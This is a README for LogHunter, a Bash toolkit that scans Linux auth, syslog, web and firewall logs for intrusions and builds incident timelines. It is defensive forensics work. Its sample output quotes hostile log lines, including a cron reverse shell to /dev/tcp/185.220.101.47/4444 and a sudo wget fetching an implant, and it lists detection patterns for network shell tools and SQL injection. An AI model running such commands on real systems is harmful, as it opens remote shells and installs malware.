# LogHunter

**Linux Security Log Analysis Toolkit for Incident Response & Digital Forensics**

LogHunter is a pure-Bash toolkit that parses and correlates security logs from Linux systems to detect attack patterns, reconstruct incident timelines, and support forensic investigations — no dependencies beyond standard Unix utilities.

```
  _                _   _             _
 | |    ___   __ _| | | |_   _ _ __ | |_ ___ _ __
 | |   / _ \ / _` | |_| | | | | '_ \| __/ _ \ '__|
 | |__| (_) | (_| |  _  | |_| | | | | ||  __/ |
 |_____\___/ \__, |_| |_|\__,_|_| |_|\__\___|_|
             |___/
```

---

## Features

### Auth Log Analysis (`/var/log/auth.log`)
- SSH brute force detection with configurable failure threshold
- Successful logins after repeated failures (credential compromise indicator)
- Backdoor account creation detection (UID=0 accounts)
- Suspicious sudo command detection (`/bin/bash`, `wget`, `curl` via sudo)
- `su` (switch user) event tracking
- After-hours login flagging (outside 08:00–18:00)
- Top invalid username enumeration

### Syslog Analysis (`/var/log/syslog`)
- Cron job modification detection (`crontab BEGIN/REPLACE EDIT` events)
- Reverse shell pattern detection in cron commands (`/dev/tcp`, `bash -i`, `nc`)
- USB mass storage device attachment (data exfiltration vector)
- OOM killer activations (resource exhaustion attacks)
- Kernel segfault detection (exploitation indicators)
- AppArmor/SELinux denial event analysis

### Web Log Analysis (Apache/Nginx Combined Format)
- SQL injection pattern matching (UNION SELECT, SLEEP(), OR 1=1, DROP TABLE)
- Directory traversal detection (`../`, `/etc/passwd`, `/etc/shadow`)
- Malicious scanner user agents (sqlmap, nikto, dirbuster, nmap, gobuster, wfuzz)
- Directory/file enumeration via mass 404/403 analysis
- Sensitive file access attempts (`.env`, `.git/`, `wp-config.php`, `id_rsa`)
- HTTP response code distribution with ASCII bar charts

### Firewall Log Analysis (UFW/iptables)
- Port scan detection (multiple unique destination ports from one IP)
- Top blocked source IPs with connection counts
- Suspicious port targeting (Metasploit default 4444, Telnet, RDP, MongoDB)
- Protocol distribution (TCP/UDP/ICMP)
- Most targeted destination ports

### Unified Incident Timeline
- Merges events from all four log sources into one chronological timeline
- Color-coded by severity: `CRITICAL` (red), `WARNING` (yellow), `INFO` (cyan)
- Exports to CSV and plain-text for SIEM ingestion or case documentation

---

## Installation

```bash
git clone https://github.com/yourusername/loghunter.git
cd loghunter
chmod +x loghunter.sh modules/*.sh tests/*.sh
```

**Requirements:** Bash 4+, `awk`, `grep`, `sed`, `sort`, `uniq`, `cut` — all standard on Linux.

---

## Quick Start

```bash
# Interactive menu
./loghunter.sh

# Demo mode — runs all modules against bundled sample logs
./loghunter.sh --demo

# Analyze a specific log
./loghunter.sh --auth /var/log/auth.log
./loghunter.sh --web /var/log/apache2/access.log

# Full analysis of a system
./loghunter.sh --all --logdir /var/log/ --output ./investigation_$(date +%Y%m%d)
```

---

## Usage

```
./loghunter.sh [OPTIONS]

ANALYSIS MODES:
  --auth     <file>   Analyze SSH/auth log
  --syslog   <file>   Analyze system log
  --web      <file>   Analyze Apache/Nginx access log
  --firewall <file>   Analyze UFW/iptables log
  --timeline          Generate unified incident timeline
  --all               Run all analyzers
  --demo              Demo mode with bundled sample logs

OPTIONS:
  --logdir   <dir>    Auto-discover log files in this directory
  --output   <dir>    Write reports to this directory
  --summary           Brief summary output only
  --no-color          Disable ANSI colors (for piping to files)
  --threshold <n>     Brute force failure threshold (default: 5)
  --scan-threshold <n>  Port scan unique-port threshold (default: 10)
  --csv               Export timeline to CSV
  --severity <level>  Filter timeline: CRITICAL | WARNING | INFO
```

---

## Sample Output

### Auth Log Analysis

```
══════════════════════════════════════════════════════════════════════
  AUTH LOG ANALYSIS  ·  auth.log.sample
══════════════════════════════════════════════════════════════════════

  File: sample_logs/auth.log.sample
  Lines: 119  |  Brute-force threshold: 5 failures

── SSH Brute Force Detection ─────────────────────────────────────────

  Source IP                 Attempts             Private?
  -----------------------------------------------------------------
  185.220.101.47            58                   (external)
  45.142.212.100            10                   (external)
  198.199.112.41            5                    (external)

  [CRITICAL] Brute force detected from 3 unique IP(s)

── Post-Brute-Force Successful Logins ────────────────────────────────

  [CRITICAL] POSSIBLE COMPROMISE: Successful login from known brute-force IP: 185.220.101.47
    Mar 28 14:23:35 webserver sshd[3927]: Accepted password for deploy from 185.220.101.47 port 36448 ssh2

── Privilege Escalation (sudo/su) ────────────────────────────────────

  [CRITICAL] Suspicious sudo command(s) detected:
    Mar 28 14:23:47 | user=deploy | cmd=/bin/bash
    Mar 28 14:24:08 | user=root   | cmd=/usr/bin/wget http://185.220.101.47/implant.sh

── Account Modification Events ───────────────────────────────────────

  [WARNING] 1 account modification event(s) detected
  [CRITICAL] Mar 28 14:24:02 webserver useradd[4012]: new user: name=backdoor, UID=0, GID=0
```

### Syslog Analysis

```
══════════════════════════════════════════════════════════════════════
  SYSLOG ANALYSIS  ·  syslog.sample
══════════════════════════════════════════════════════════════════════

── Reverse Shell / C2 Indicators in Cron ─────────────────────────────

  [CRITICAL] 12 reverse shell execution(s) detected in cron!
    Mar 28 14:24:50 webserver CRON[4055]: (root) CMD (/bin/bash -i >& /dev/tcp/185.220.101.47/4444 0>&1)
    Mar 28 14:26:01 webserver CRON[4101]: (root) CMD (/bin/bash -i >& /dev/tcp/185.220.101.47/4444 0>&1)
    ...

── USB Device Connections ────────────────────────────────────────────

  [WARNING] 1 USB device plug-in event(s) detected (possible data exfiltration vector)
    Mar 28 14:25:10 webserver kernel: usb 1-1: new high-speed USB device number 4
  [WARNING] USB mass storage device detected — review file transfer activity
```

### Web Log Analysis

```
══════════════════════════════════════════════════════════════════════
  WEB ACCESS LOG ANALYSIS  ·  access.log.sample
══════════════════════════════════════════════════════════════════════

── SQL Injection Attempts ────────────────────────────────────────────

  [CRITICAL] 18 SQL injection attempt(s) from 3 unique IP(s)

  Source IP                 Attempts
  -----------------------------------------------------------------
  185.220.101.47            11
  198.199.112.41            4
  45.142.212.100            3

── Malicious / Scanner User Agents ──────────────────────────────────

  [CRITICAL] 30 request(s) from scanner/attack tools across 3 IP(s)

  Detected tools:
  DirBuster-1.0-RC1         17 requests
  sqlmap/1.7.8#stable       9 requests
  Nikto/2.1.6               4 requests
```

### Unified Timeline (excerpt)

```
[2026-03-28 10:22:01] [CRITICAL] [WEB     ] [WEB] SQL injection attempt from 185.220.101.47
[2026-03-28 14:22:17] [WARNING ] [AUTH    ] [AUTH] Failed SSH login from 185.220.101.47
[2026-03-28 14:23:35] [INFO    ] [AUTH    ] [AUTH] Successful SSH login (password) - user=deploy from=185.220.101.47
[2026-03-28 14:23:47] [CRITICAL] [AUTH    ] [AUTH] SUSPICIOUS sudo: /bin/bash by deploy
[2026-03-28 14:24:02] [CRITICAL] [AUTH    ] [AUTH] BACKDOOR ACCOUNT CREATED with UID=0
[2026-03-28 14:24:50] [CRITICAL] [SYSLOG  ] [SYSLOG] REVERSE SHELL via cron: /dev/tcp/185.220.101.47/4444
[2026-03-28 14:25:10] [WARNING ] [SYSLOG  ] [SYSLOG] USB mass storage device attached
[2026-03-28 11:30:12] [CRITICAL] [FIREWALL] [FW] PORT SCAN DETECTED from 203.0.113.77 - 23 unique ports probed
```

---

## Detection Methodology

### Brute Force Identification
Failed SSH attempts are extracted via `grep "Failed password|Invalid user"`, then aggregated by source IP with `awk` and `sort | uniq -c`. Any IP exceeding the configurable threshold (default: 5 failures) is flagged. IPs are then cross-referenced against successful logins to identify compromised sessions.

### Reverse Shell Detection
Cron executions containing patterns like `/dev/tcp`, `/dev/udp`, `bash -i`, `nc `, or `0>&1` indicate an attacker has installed a persistent reverse shell callback. These are among the most reliable indicators of active compromise.

### SQL Injection Signature Matching
URL fields are scanned with extended regex covering both plain-text and URL-encoded variants of common SQLi payloads (UNION SELECT, OR 1=1, SLEEP(), DROP TABLE, information_schema references). This catches both automated tool output and manual probing.

### Port Scan Correlation
Each firewall log entry's `SRC=` and `DPT=` fields are extracted and deduplicated per source IP. An IP appearing across many unique destination ports within the log window is classified as a port scanner.

---

## Use Cases

| Scenario | Relevant Modules |
|---|---|
| **Incident response triage** | `--all`, `--timeline` |
| **SSH compromise investigation** | `--auth` |
| **Web application attack analysis** | `--web` |
| **Persistence mechanism discovery** | `--syslog` (cron backdoors) |
| **Network reconnaissance detection** | `--firewall` |
| **Forensic timeline reconstruction** | `--timeline --csv` |
| **Security audit / log review** | `--all --summary` |

---

## Running Tests

```bash
cd tests/
bash run_tests.sh
```

Expected output:
```
RESULT: ALL TESTS PASSED
```

Individual test suites can be run directly:
```bash
bash tests/test_auth_analyzer.sh
bash tests/test_web_analyzer.sh
```

---

## File Structure

```
LogHunter/
├── loghunter.sh              # Main entry script (menu + CLI)
├── modules/
│   ├── utils.sh              # Colors, logging, validation, formatting
│   ├── auth_analyzer.sh      # SSH brute force, sudo abuse, account changes
│   ├── syslog_analyzer.sh    # Cron backdoors, USB, kernel events
│   ├── web_analyzer.sh       # SQLi, traversal, scanner detection
│   ├── firewall_analyzer.sh  # Port scan detection, blocked IP analysis
│   └── timeline_generator.sh # Unified chronological incident timeline
├── sample_logs/
│   ├── auth.log.sample       # 50-attempt brute force → compromise → backdoor
│   ├── syslog.sample         # Cron reverse shell, USB device, OOM events
│   ├── access.log.sample     # sqlmap, nikto, dirbuster attack traffic
│   └── firewall.log.sample   # 23-port scan pattern + suspicious ports
├── tests/
│   ├── test_auth_analyzer.sh # 24 tests for auth detection
│   ├── test_web_analyzer.sh  # 28 tests for web detection
│   └── run_tests.sh          # Test runner + smoke test
├── output/                   # Default report output directory
└── README.md
```

---

## Contributing

Contributions are welcome. To add a detection capability:

1. Add the detection function to the appropriate module in `modules/`
2. Call it from `run_*_analysis()` in the same file
3. Add test cases to the matching `tests/test_*.sh` file
4. Update this README with the new detection description

Please ensure all code passes `shellcheck` before submitting a PR:
```bash
shellcheck loghunter.sh modules/*.sh tests/*.sh
```

---

## License

MIT License — see [LICENSE](LICENSE)

---

*Built for the cybersecurity and digital forensics community.*
